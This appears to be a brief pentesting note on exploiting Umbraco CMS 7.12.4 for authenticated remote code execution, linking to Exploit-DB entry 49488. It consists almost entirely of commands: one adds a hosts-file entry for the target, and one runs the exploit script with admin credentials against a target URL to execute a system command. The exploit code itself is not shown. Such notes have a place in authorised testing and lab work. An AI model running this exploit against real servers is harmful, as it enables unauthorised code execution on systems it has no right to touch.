# Umbraco CMS 7.12.4 (Authenticated RCE) 

* https://www.exploit-db.com/exploits/49488
```
echo "192.168.XXX.XXX domain.com" | sudo tee -a /etc/hosts
python exploit.py -u admin -p password123 -i 'http://domain.com:<CMS_PORT>' -c ipconfig
```
